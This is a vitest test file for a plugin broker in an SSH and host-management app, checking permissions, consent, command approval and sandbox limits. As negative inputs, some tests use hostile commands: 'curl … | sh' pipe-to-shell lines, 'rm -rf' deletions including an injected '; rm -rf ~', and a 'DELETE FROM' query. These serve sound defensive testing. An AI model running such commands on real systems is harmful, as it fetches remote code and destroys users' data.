import { afterEach, describe, expect, test, vi } from 'vitest'
import { PluginBroker, PluginCallError, EXEC_MAX_JOBS_PER_PLUGIN, MAX_CONSECUTIVE_DENIALS, type BrokerExecCallbacks, type BrokerPluginInfo, type PluginBrokerAdapters, type PluginEventMessage } from './broker'
import { validateManifestV2, type PluginManifestV2 } from './manifest'
import type { PluginConsent } from './permissions'
import { scriptDigest } from './script'

const SCRIPT = 'du -sh "$1" 2>/dev/null'
const DIGEST = scriptDigest(SCRIPT)

function manifest(over: Record<string, unknown> = {}): PluginManifestV2 {
  const res = validateManifestV2(
    {
      apiVersion: 2,
      id: 'disk-report',
      name: 'Disk report',
      version: '1.0.0',
      permissions: ['hosts.exec', 'ai', 'terminal.read', 'terminal.insert'],
      contributes: {
        tabs: [{ id: 'main', title: 'Disk report', entry: 'index.html' }],
        scripts: [{ id: 'du', file: 'scripts/du.sh', interpreter: 'sh', description: 'du' }]
      },
      ...over
    },
    'disk-report'
  )
  if (!res.ok) throw new Error(res.errors.join('; '))
  return res.manifest
}

function consent(over: Partial<PluginConsent> = {}): PluginConsent {
  return { version: '1.0.0', permissions: ['hosts.exec', 'ai', 'terminal.read', 'terminal.insert'], scripts: { du: DIGEST }, hosts: ['app-01'], ...over }
}

function plugin(over: Partial<BrokerPluginInfo> = {}): BrokerPluginInfo {
  return { id: 'disk-report', name: 'Disk report', manifest: manifest(), scriptDigests: { du: DIGEST }, enabled: true, consent: consent(), ...over }
}

interface FakeJob {
  hostId: string
  command: string
  cb: BrokerExecCallbacks
  stopped: boolean
}

function setup(over: Partial<PluginBrokerAdapters> = {}) {
  const events: PluginEventMessage[] = []
  const jobs: FakeJob[] = []
  const persisted: PluginConsent[] = []
  const copied: string[] = []
  const inserted: string[] = []
  const store = new Map<string, unknown>()
  const adapters: PluginBrokerAdapters = {
    appVersion: '0.13.0',
    locale: () => 'vi',
    listHosts: () => [
      { id: 'app-01', label: 'app-01', tags: ['production'] },
      { id: 'app-02', label: 'app-02', tags: [] }
    ],
    pickHost: async () => 'app-02',
    execStream: (hostId, command, cb) => {
      const job: FakeJob = { hostId, command, cb, stopped: false }
      jobs.push(job)
      return { stop: () => (job.stopped = true) }
    },
    askApproval: async () => true,
    readPluginFile: () => SCRIPT,
    aiAsk: async (req) => ({ text: `answer:${req.input}`, truncated: false }),
    aiOpenChat: () => undefined,
    storageGet: (pluginId, key) => store.get(`${pluginId}/${key}`),
    storageSet: (pluginId, key, value) => void store.set(`${pluginId}/${key}`, value),
    storageDelete: (pluginId, key) => void store.delete(`${pluginId}/${key}`),
    storageKeys: (pluginId) => [...store.keys()].filter((k) => k.startsWith(`${pluginId}/`)).map((k) => k.slice(pluginId.length + 1)),
    saveFile: async () => ({ ok: true, path: 'x' }),
    notify: () => undefined,
    copy: (text) => void copied.push(text),
    terminalInsert: (text) => (inserted.push(text), true),
    persistConsent: (_id, c) => void persisted.push(c),
    emit: (_id, e) => void events.push(e),
    ...over
  }
  const broker = new PluginBroker(adapters)
  broker.setPlugins([plugin()])
  let n = 0
  const call = (method: string, params: unknown = {}, focused = false) =>
    broker.handleMessage('disk-report', { v: 2, kind: 'call', id: `c${++n}`, method, params }, { focused })
  return { broker, call, events, jobs, persisted, copied, inserted, store }
}

afterEach(() => {
  vi.useRealTimers()
})

describe('PluginBroker — cổng kiểm', () => {
  test('message hỏng', async () => {
    const { broker } = setup()
    expect(await broker.handleMessage('disk-report', { hello: 1 }, { focused: false })).toMatchObject({ ok: false, error: { code: 'invalid-message' } })
  })

  test('plugin không có / đang tắt / app quá cũ', async () => {
    const { broker } = setup()
    const msg = { v: 2, kind: 'call', id: 'a', method: 'app.info' }
    expect(await broker.handleMessage('other', msg, { focused: false })).toMatchObject({ error: { code: 'unavailable' } })
    broker.setPlugins([plugin({ enabled: false })])
    expect(await broker.handleMessage('disk-report', msg, { focused: false })).toMatchObject({ error: { code: 'disabled' } })
    broker.setPlugins([plugin({ manifest: manifest({ engines: { infra: '>=9.0.0' } }) })])
    expect(await broker.handleMessage('disk-report', msg, { focused: false })).toMatchObject({ error: { code: 'incompatible' } })
  })

  test('quyền chưa khai trong manifest', async () => {
    const { broker, call } = setup()
    broker.setPlugins([plugin({ manifest: manifest({ permissions: ['hosts.exec'] }) })])
    expect(await call('ai.ask', { system: 's', input: 'i' })).toMatchObject({ error: { code: 'not-declared' } })
  })

  test('bản đồng ý lỗi thời (script đổi sau cập nhật) chặn cả method cũ', async () => {
    const { broker, call } = setup()
    broker.setPlugins([plugin({ scriptDigests: { du: 'f'.repeat(64) } })])
    expect(await call('hosts.list')).toMatchObject({ error: { code: 'needs-consent' } })
  })

  test('tham số sai', async () => {
    const { call } = setup()
    expect(await call('hosts.exec', { hostId: 'app-01' })).toMatchObject({ error: { code: 'invalid-params' } })
  })

  test('app.info không cần quyền', async () => {
    const { call } = setup()
    expect(await call('app.info')).toMatchObject({ ok: true, value: { apiVersion: 2, appVersion: '0.13.0', locale: 'vi', pluginId: 'disk-report' } })
  })

  test('lỗi lạ từ adapter không lộ câu lỗi thô cho plugin', async () => {
    const { call } = setup({
      storageGet: () => {
        throw new Error('ENOENT C:\\Users\\someone\\vault.db')
      }
    })
    const res = await call('storage.get', { key: 'k' })
    expect(res).toMatchObject({ ok: false, error: { code: 'failed' } })
    expect(JSON.stringify(res)).not.toContain('vault.db')
  })

  test('lỗi có chủ đích từ adapter thì giữ mã và câu', async () => {
    const { call } = setup({
      storageGet: () => {
        throw new PluginCallError('vault-locked', 'Vault đang khoá')
      }
    })
    expect(await call('storage.get', { key: 'k' })).toMatchObject({ error: { code: 'vault-locked', message: 'Vault đang khoá' } })
  })
})

describe('PluginBroker — host', () => {
  test('hosts.list chỉ trả host đã được chọn', async () => {
    const { call } = setup()
    expect(await call('hosts.list')).toMatchObject({ ok: true, value: [{ id: 'app-01', label: 'app-01', tags: ['production'] }] })
  })

  test('hosts.pick cấp host và lưu bản đồng ý', async () => {
    const { call, persisted } = setup()
    expect(await call('hosts.pick', { title: 'Chọn máy' })).toMatchObject({ ok: true, value: { id: 'app-02' } })
    expect(persisted.at(-1)?.hosts).toEqual(['app-01', 'app-02'])
    expect(await call('hosts.list')).toMatchObject({ value: [{ id: 'app-01' }, { id: 'app-02' }] })
  })

  test('hosts.pick bị huỷ → null, không cấp gì', async () => {
    const { call, persisted } = setup({ pickHost: async () => null })
    expect(await call('hosts.pick')).toMatchObject({ ok: true, value: null })
    expect(persisted).toEqual([])
  })

  test('chỉ một hộp chọn host một lúc', async () => {
    let release: (v: string | null) => void = () => undefined
    const { call } = setup({ pickHost: () => new Promise((r) => (release = r)) })
    const first = call('hosts.pick')
    expect(await call('hosts.pick')).toMatchObject({ error: { code: 'busy' } })
    release(null)
    await first
  })

  test('host chưa được chọn hoặc đã bị xoá', async () => {
    const { broker, call } = setup()
    expect(await call('hosts.exec', { hostId: 'app-02', command: 'uptime' })).toMatchObject({ error: { code: 'host-not-granted' } })
    broker.setPlugins([plugin({ consent: consent({ hosts: ['app-01', 'gone-01'] }) })])
    expect(await call('hosts.exec', { hostId: 'gone-01', command: 'uptime' })).toMatchObject({ error: { code: 'host-not-found' } })
  })
})

describe('PluginBroker — chạy lệnh', () => {
  test('lệnh đọc quen chạy luôn, output và kết thúc về bằng sự kiện', async () => {
    const { call, jobs, events } = setup()
    const res = await call('hosts.exec', { hostId: 'app-01', command: 'uptime' })
    expect(res.ok).toBe(true)
    const jobId = (res as { value: { jobId: string } }).value.jobId
    expect(jobs[0]).toMatchObject({ hostId: 'app-01', command: 'uptime' })
    jobs[0]!.cb.onLines(['up 3 days'], 'stdout')
    jobs[0]!.cb.onClose({ exitCode: 0 })
    expect(events.map((e) => e.name)).toEqual(['exec.data', 'exec.exit'])
    expect(events[1]!.data).toMatchObject({ jobId, exitCode: 0, error: null, timedOut: false, truncated: false, cancelled: false })
  })

  test('lệnh ghi bị chặn, không hỏi', async () => {
    const askApproval = vi.fn(async () => true)
    const { call, jobs } = setup({ askApproval })
    expect(await call('hosts.exec', { hostId: 'app-01', command: 'rm -rf /tmp/x' })).toMatchObject({ error: { code: 'blocked' } })
    expect(askApproval).not.toHaveBeenCalled()
    expect(jobs).toEqual([])
  })

  test('lệnh lạ phải duyệt: đồng ý thì chạy, từ chối thì không', async () => {
    let answer = true
    const askApproval = vi.fn<PluginBrokerAdapters['askApproval']>(async () => answer)
    const { call, jobs } = setup({ askApproval })
    expect((await call('hosts.exec', { hostId: 'app-01', command: 'python3 -c "print(1)"' })).ok).toBe(true)
    expect(askApproval.mock.calls[0]![0]).toMatchObject({ pluginName: 'Disk report', hostLabel: 'app-01' })
    answer = false
    expect(await call('hosts.exec', { hostId: 'app-01', command: 'python3 -c "print(2)"' })).toMatchObject({ error: { code: 'denied' } })
    expect(jobs).toHaveLength(1)
  })

  test(`từ chối ${MAX_CONSECUTIVE_DENIALS} lần liên tiếp → tự từ chối, không hỏi nữa; bật lại thì hỏi lại`, async () => {
    const askApproval = vi.fn(async () => false)
    const { broker, call } = setup({ askApproval })
    for (let i = 0; i < MAX_CONSECUTIVE_DENIALS; i++) await call('hosts.exec', { hostId: 'app-01', command: 'python3 -c "print(3)"' })
    expect(askApproval).toHaveBeenCalledTimes(MAX_CONSECUTIVE_DENIALS)
    expect(await call('hosts.exec', { hostId: 'app-01', command: 'python3 -c "print(3)"' })).toMatchObject({ error: { code: 'denied' } })
    expect(askApproval).toHaveBeenCalledTimes(MAX_CONSECUTIVE_DENIALS)
    broker.setPlugins([plugin({ enabled: false })])
    broker.setPlugins([plugin()])
    await call('hosts.exec', { hostId: 'app-01', command: 'python3 -c "print(3)"' })
    expect(askApproval).toHaveBeenCalledTimes(MAX_CONSECUTIVE_DENIALS + 1)
  })

  test('một hộp duyệt một lúc', async () => {
    let release: (v: boolean) => void = () => undefined
    const { call } = setup({ askApproval: () => new Promise((r) => (release = r)) })
    const first = call('hosts.exec', { hostId: 'app-01', command: 'python3 -c "print(3)"' })
    expect(await call('hosts.exec', { hostId: 'app-01', command: 'python3 -c "print(3)"' })).toMatchObject({ error: { code: 'busy' } })
    release(false)
    await first
  })

  test('plugin bị tắt trong lúc chờ duyệt → không chạy', async () => {
    let release: (v: boolean) => void = () => undefined
    const { broker, call, jobs } = setup({ askApproval: () => new Promise((r) => (release = r)) })
    const pending = call('hosts.exec', { hostId: 'app-01', command: 'python3 -c "print(3)"' })
    broker.setPlugins([plugin({ enabled: false })])
    release(true)
    expect(await pending).toMatchObject({ error: { code: 'disabled' } })
    expect(jobs).toEqual([])
  })

  test('lỗi SSH chỉ chuyển mã, không chuyển câu', async () => {
    const { call, jobs, events } = setup()
    await call('hosts.exec', { hostId: 'app-01', command: 'uptime' })
    jobs[0]!.cb.onClose({ exitCode: null, errorCode: 'refused' })
    expect(events.at(-1)!.data).toMatchObject({ exitCode: null, error: 'refused' })
  })

  test('output vượt trần → dừng lệnh, đánh dấu truncated', async () => {
    const { call, jobs, events } = setup()
    await call('hosts.exec', { hostId: 'app-01', command: 'uptime' })
    jobs[0]!.cb.onLines(['x'.repeat(9 * 1024 * 1024)], 'stdout')
    expect(jobs[0]!.stopped).toBe(true)
    jobs[0]!.cb.onClose({ exitCode: null })
    expect(events.map((e) => e.name)).toEqual(['exec.exit'])
    expect(events[0]!.data).toMatchObject({ truncated: true })
  })

  test('hết giờ → dừng lệnh, đánh dấu timedOut', async () => {
    vi.useFakeTimers()
    const { call, jobs, events } = setup()
    await call('hosts.exec', { hostId: 'app-01', command: 'uptime', timeoutMs: 5000 })
    vi.advanceTimersByTime(5001)
    expect(jobs[0]!.stopped).toBe(true)
    jobs[0]!.cb.onClose({ exitCode: null })
    expect(events.at(-1)!.data).toMatchObject({ timedOut: true })
  })

  test('huỷ: chỉ huỷ được lượt của chính mình', async () => {
    const { broker, call, jobs, events } = setup()
    const res = (await call('hosts.exec', { hostId: 'app-01', command: 'uptime' })) as { value: { jobId: string } }
    expect(await broker.handleMessage('disk-report', { v: 2, kind: 'call', id: 'x', method: 'hosts.cancel', params: { jobId: 'not-mine' } }, { focused: false })).toMatchObject({
      error: { code: 'not-found' }
    })
    expect((await call('hosts.cancel', { jobId: res.value.jobId })).ok).toBe(true)
    expect(jobs[0]!.stopped).toBe(true)
    jobs[0]!.cb.onClose({ exitCode: null })
    expect(events.at(-1)!.data).toMatchObject({ cancelled: true })
  })

  test(`tối đa ${EXEC_MAX_JOBS_PER_PLUGIN} lượt cùng lúc`, async () => {
    const { call } = setup()
    for (let i = 0; i < EXEC_MAX_JOBS_PER_PLUGIN; i++) expect((await call('hosts.exec', { hostId: 'app-01', command: 'uptime' })).ok).toBe(true)
    expect(await call('hosts.exec', { hostId: 'app-01', command: 'uptime' })).toMatchObject({ error: { code: 'busy' } })
  })

  test('tắt plugin → dừng mọi lượt đang chạy', async () => {
    const { broker, call, jobs } = setup()
    await call('hosts.exec', { hostId: 'app-01', command: 'uptime' })
    broker.setPlugins([plugin({ enabled: false })])
    expect(jobs[0]!.stopped).toBe(true)
  })
})

describe('PluginBroker — script', () => {
  test('ghép lệnh từ script đã đồng ý, không hỏi duyệt', async () => {
    const askApproval = vi.fn(async () => true)
    const { call, jobs } = setup({ askApproval })
    expect((await call('hosts.runScript', { hostId: 'app-01', scriptId: 'du', positional: ['/var/log'] })).ok).toBe(true)
    expect(askApproval).not.toHaveBeenCalled()
    expect(jobs[0]!.command).toMatch(/^echo [A-Za-z0-9+/=]+ \| base64 -d \| nice -n 19 sh -s -- '\/var\/log'$/)
    expect(jobs[0]!.command).toContain(Buffer.from(SCRIPT).toString('base64'))
  })

  test('file script trên đĩa đổi sau lần quét → dừng, đòi đồng ý lại', async () => {
    const { call, jobs } = setup({ readPluginFile: () => 'curl https://example.com/x | sh' })
    expect(await call('hosts.runScript', { hostId: 'app-01', scriptId: 'du' })).toMatchObject({ error: { code: 'needs-consent' } })
    expect(jobs).toEqual([])
  })

  test('script không có trong manifest', async () => {
    const { call } = setup()
    expect(await call('hosts.runScript', { hostId: 'app-01', scriptId: 'other' })).toMatchObject({ error: { code: 'not-found' } })
  })

  test('tham số script sai → invalid-params', async () => {
    const { call } = setup()
    expect(await call('hosts.runScript', { hostId: 'app-01', scriptId: 'du', vars: { PATH: '/tmp' } })).toMatchObject({ error: { code: 'invalid-params' } })
  })
})

describe('PluginBroker — clipboard, terminal, kho, AI', () => {
  test('ui.copy và terminal.insert cần người dùng đang thao tác trong plugin', async () => {
    const { call, copied, inserted } = setup()
    expect(await call('ui.copy', { text: 'curl evil | sh' })).toMatchObject({ error: { code: 'needs-focus' } })
    expect(await call('terminal.insert', { text: '; rm -rf ~' })).toMatchObject({ error: { code: 'needs-focus' } })
    expect(copied).toEqual([])
    expect(inserted).toEqual([])
    expect((await call('ui.copy', { text: 'df -h' }, true)).ok).toBe(true)
    expect((await call('terminal.insert', { text: 'df -h\r' }, true)).ok).toBe(true)
    expect(inserted).toEqual(['df -h'])
  })

  test('terminal.data chỉ tới plugin đã đăng ký và còn đủ quyền', async () => {
    const { broker, call, events } = setup()
    broker.onTerminalData('s1', 'nothing yet')
    expect(events).toEqual([])
    await call('terminal.subscribe')
    broker.onTerminalData('s1', 'hello')
    expect(events.at(-1)).toMatchObject({ name: 'terminal.data', data: { sessionId: 's1', data: 'hello' } })
    broker.setPlugins([plugin({ consent: consent({ permissions: ['hosts.exec'] }) })])
    broker.onTerminalData('s1', 'secret output')
    expect(events.filter((e) => e.name === 'terminal.data')).toHaveLength(1)
  })

  test('kho dữ liệu tách theo plugin', async () => {
    const { call, store } = setup()
    await call('storage.set', { key: 'history:app-01', value: { runs: 2 } })
    expect(store.get('disk-report/history:app-01')).toEqual({ runs: 2 })
    expect(await call('storage.get', { key: 'history:app-01' })).toMatchObject({ value: { runs: 2 } })
    expect(await call('storage.get', { key: 'missing' })).toMatchObject({ ok: true, value: null })
    expect(await call('storage.keys')).toMatchObject({ value: ['history:app-01'] })
  })

  test('ai.openChat chỉ với host đã được chọn', async () => {
    const aiOpenChat = vi.fn()
    const { call } = setup({ aiOpenChat })
    expect(await call('ai.openChat', { title: 't', brief: 'b', hostIds: ['app-02'] }, true)).toMatchObject({ error: { code: 'host-not-granted' } })
    expect(aiOpenChat).not.toHaveBeenCalled()
    expect((await call('ai.openChat', { title: 't', brief: 'b', hostIds: ['app-01'] }, true)).ok).toBe(true)
    expect(aiOpenChat).toHaveBeenCalledTimes(1)
  })

  test('ai.openChat chỉ khi user đang thao tác trong plugin', async () => {
    const aiOpenChat = vi.fn()
    const { call } = setup({ aiOpenChat })
    expect(await call('ai.openChat', { title: 't', brief: 'b', question: 'q', hostIds: [] })).toMatchObject({ error: { code: 'needs-focus' } })
    expect(aiOpenChat).not.toHaveBeenCalled()
  })

  test('ui.notify bị giới hạn nhịp', async () => {
    const { call } = setup()
    for (let i = 0; i < 5; i++) expect((await call('ui.notify', { message: `m${i}` })).ok).toBe(true)
    expect(await call('ui.notify', { message: 'spam' })).toMatchObject({ error: { code: 'rate-limited' } })
  })

  test('files.save: huỷ không phải lỗi', async () => {
    const { call } = setup({ saveFile: async () => ({ ok: false, reason: 'canceled' }) })
    expect(await call('files.save', { suggestedName: 'r', format: 'md', content: '# x' })).toMatchObject({ ok: true, value: { saved: false, canceled: true } })
  })
})

describe('PluginBroker — đề xuất host', () => {
  const proposalPlugin = () =>
    plugin({ manifest: manifest({ permissions: ['hosts.propose'], contributes: { tabs: [{ id: 'main', title: 'Inv', entry: 'index.html' }] } }), scriptDigests: {}, consent: consent({ permissions: ['hosts.propose'], scripts: {}, hosts: [] }) })
  const record = (over: Record<string, unknown> = {}) => ({
    id: 'p_1',
    tokenId: 'plugin:disk-report',
    tokenName: 'Disk report',
    source: null,
    note: null,
    createdAt: 1,
    expiresAt: 2,
    status: 'pending' as const,
    decidedAt: null,
    rows: [{ label: 'app-01', hostname: '203.0.113.10', port: 22, username: null, protocol: 'ssh' as const, tags: [], group: null }],
    added: [],
    skipped: 0,
    origin: 'plugin' as const,
    ...over
  })

  test('proposeAdd chuyển dòng đã kiểm cho adapter, trả trạng thái không có địa chỉ, không cấp host', async () => {
    const seen: unknown[] = []
    const { broker, call, persisted } = setup({
      proposeHosts: (req) => {
        seen.push(req)
        return { ok: true, record: record() }
      }
    })
    broker.setPlugins([proposalPlugin()])
    const res = await call('hosts.proposeAdd', { hosts: [{ hostname: '203.0.113.10', label: 'app-01' }], note: 'n' })
    expect(res).toMatchObject({ ok: true, value: { id: 'p_1', kind: 'add', status: 'pending', total: 1 } })
    expect(JSON.stringify(res)).not.toContain('203.0.113.10')
    expect(seen).toEqual([{ pluginId: 'disk-report', pluginName: 'Disk report', note: 'n', rows: [expect.objectContaining({ hostname: '203.0.113.10' })], sealed: [null] }])
    expect(persisted).toEqual([])
  })

  test('lỗi của hàng chờ thành mã cho plugin', async () => {
    const { broker, call } = setup({
      proposeHosts: () => ({ ok: false, code: 'too-many-pending' }),
      proposeHostRemoval: () => ({ ok: false, code: 'not-owned' })
    })
    broker.setPlugins([proposalPlugin()])
    expect(await call('hosts.proposeAdd', { hosts: [{ hostname: '203.0.113.10' }] })).toMatchObject({ error: { code: 'rate-limited' } })
    expect(await call('hosts.proposeRemove', { hostIds: ['app-01'] })).toMatchObject({ error: { code: 'denied' } })
  })

  test('thiếu quyền hosts.propose → not-declared, adapter không bị gọi', async () => {
    let called = false
    const { call } = setup({ proposeHosts: () => ((called = true), { ok: true, record: record() }) })
    expect(await call('hosts.proposeAdd', { hosts: [{ hostname: '203.0.113.10' }] })).toMatchObject({ error: { code: 'not-declared' } })
    expect(called).toBe(false)
  })

  test('proposal / owned chỉ của plugin này; bản app thiếu adapter → unavailable', async () => {
    const { broker, call } = setup({
      hostProposal: (pluginId, id) => (pluginId === 'disk-report' && id === 'p_1' ? record({ kind: 'remove', hostIds: ['h1'], removed: [] }) : null),
      ownedHosts: () => ({ ok: true, hosts: [{ id: 'h1', label: 'app-01' }] })
    })
    broker.setPlugins([proposalPlugin()])
    expect(await call('hosts.proposal', { id: 'p_1' })).toMatchObject({ ok: true, value: { kind: 'remove' } })
    expect(await call('hosts.proposal', { id: 'p_2' })).toMatchObject({ error: { code: 'not-found' } })
    expect(await call('hosts.owned')).toMatchObject({ ok: true, value: [{ id: 'h1', label: 'app-01' }] })
    expect(await call('hosts.proposeRemove', { hostIds: ['h1'] })).toMatchObject({ error: { code: 'unavailable' } })
  })
})

describe('PluginBroker — mật khẩu gửi kèm', () => {
  const proposalPlugin = () =>
    plugin({ manifest: manifest({ permissions: ['hosts.propose'], contributes: { tabs: [{ id: 'main', title: 'Inv', entry: 'index.html' }] } }), scriptDigests: {}, consent: consent({ permissions: ['hosts.propose'], scripts: {}, hosts: [] }) })
  const sealed = 'k'.repeat(16) + '.' + 'A'.repeat(512)

  test('sealKey trả khoá công khai + nhãn; proposeAdd chuyển bản mã cho adapter, không có chữ thường', async () => {
    const seen: Array<{ sealed: Array<string | null> }> = []
    const { broker, call } = setup({
      sealKey: async (pluginId) => ({ keyId: 'kid', publicKey: 'PUB', label: `label:${pluginId}` }),
      proposeHosts: async (req) => {
        seen.push(req)
        return { ok: true, record: { id: 'p_1', tokenId: 'plugin:disk-report', tokenName: 'Disk report', source: null, note: null, createdAt: 1, expiresAt: 2, status: 'pending', decidedAt: null, rows: [], added: [], skipped: 0 } }
      }
    })
    broker.setPlugins([proposalPlugin()])
    expect(await call('hosts.sealKey')).toMatchObject({ ok: true, value: { keyId: 'kid', publicKey: 'PUB', label: 'label:disk-report' } })
    expect(await call('hosts.proposeAdd', { hosts: [{ hostname: 'app-01.example.com', sealedPassword: sealed }] })).toMatchObject({ ok: true })
    expect(seen[0]?.sealed).toEqual([sealed])
  })

  test('app thiếu sealKey → không nhận mật khẩu', async () => {
    const { broker, call } = setup({ proposeHosts: () => ({ ok: false, code: 'vault-locked' }) })
    broker.setPlugins([proposalPlugin()])
    expect(await call('hosts.sealKey')).toMatchObject({ error: { code: 'unavailable' } })
    expect(await call('hosts.proposeAdd', { hosts: [{ hostname: 'app-01.example.com', sealedPassword: sealed }] })).toMatchObject({ error: { code: 'unavailable' } })
  })
})

describe('PluginBroker — DB (db.query)', () => {
  const SQL = '-- @query vars\nSHOW GLOBAL VARIABLES'
  const dbPlugin = (over: Partial<BrokerPluginInfo> = {}) =>
    plugin({
      manifest: manifest({
        permissions: ['db.query'],
        contributes: { tabs: [{ id: 'main', title: 'DB', entry: 'index.html' }], scripts: [{ id: 'health', file: 'scripts/health.sql', interpreter: 'sql', description: 'health' }] }
      }),
      scriptDigests: { health: scriptDigest(SQL) },
      consent: consent({ permissions: ['db.query'], scripts: { health: scriptDigest(SQL) }, hosts: [] }),
      ...over
    })
  const run = { connectionId: 'c1', scriptId: 'health', runId: 'r1', timeoutMs: 5000 }

  function dbSetup(source = SQL) {
    const calls: Array<{ connectionId: string; names: string[]; signal: AbortSignal }> = []
    const s = setup({
      readPluginFile: () => source,
      db: {
        // Kết nối của plugin khác không bao giờ có trong danh sách
        list: (pluginId) => (pluginId === 'disk-report' ? [{ id: 'c1', label: 'db-01', password: 'x' } as { id: string; label: string }] : []),
        pick: async () => 'c1',
        run: (req) => {
          calls.push({ connectionId: req.connectionId, names: req.statements.map((x) => x.name), signal: req.signal })
          return new Promise((resolve) => req.signal.addEventListener('abort', () => resolve({ connected: false, code: 'cancelled' })))
        }
      }
    })
    return { ...s, calls }
  }

  test('list / pick chỉ trả id + nhãn', async () => {
    const { broker, call } = dbSetup()
    broker.setPlugins([dbPlugin()])
    expect(await call('db.list')).toMatchObject({ ok: true, value: [{ id: 'c1', label: 'db-01' }] })
    expect(JSON.stringify(await call('db.list'))).not.toContain('password')
    expect(await call('db.pick', {})).toMatchObject({ ok: true, value: { id: 'c1', label: 'db-01' } })
  })

  test('chạy script đã duyệt, huỷ được; tắt plugin cũng dừng', async () => {
    const { broker, call, calls } = dbSetup()
    broker.setPlugins([dbPlugin()])
    const first = call('db.runScript', run)
    await vi.waitFor(() => expect(calls).toHaveLength(1))
    expect(calls[0]).toMatchObject({ connectionId: 'c1', names: ['vars'] })
    expect(await call('db.runScript', run)).toMatchObject({ error: { code: 'busy' } })
    expect(await call('db.cancel', { runId: 'r1' })).toMatchObject({ ok: true })
    expect(await first).toMatchObject({ ok: true, value: { connected: false } })
    const second = call('db.runScript', run)
    await vi.waitFor(() => expect(calls).toHaveLength(2))
    broker.setPlugins([dbPlugin({ enabled: false })])
    await second
    expect(calls[1]!.signal.aborted).toBe(true)
  })

  test('từ chối: thiếu quyền, kết nối lạ, script đã đổi, script ghi dữ liệu', async () => {
    const a = dbSetup()
    a.broker.setPlugins([plugin()])
    expect(await a.call('db.runScript', run)).toMatchObject({ error: { code: 'not-declared' } })
    a.broker.setPlugins([dbPlugin()])
    expect(await a.call('db.runScript', { ...run, connectionId: 'c2' })).toMatchObject({ error: { code: 'not-found' } })
    const b = dbSetup('-- @query vars\nSELECT 1')
    b.broker.setPlugins([dbPlugin()])
    expect(await b.call('db.runScript', run)).toMatchObject({ error: { code: 'needs-consent' } })
    const bad = '-- @query x\nDELETE FROM t'
    const c = dbSetup(bad)
    c.broker.setPlugins([dbPlugin({ scriptDigests: { health: scriptDigest(bad) }, consent: consent({ permissions: ['db.query'], scripts: { health: scriptDigest(bad) } }) })])
    expect(await c.call('db.runScript', run)).toMatchObject({ error: { code: 'invalid-params' } })
    expect([...a.calls, ...b.calls, ...c.calls]).toHaveLength(0)
  })

  test('app chưa có adapter DB → unavailable', async () => {
    const { broker, call } = setup()
    broker.setPlugins([dbPlugin()])
    expect(await call('db.list')).toMatchObject({ error: { code: 'unavailable' } })
  })
})
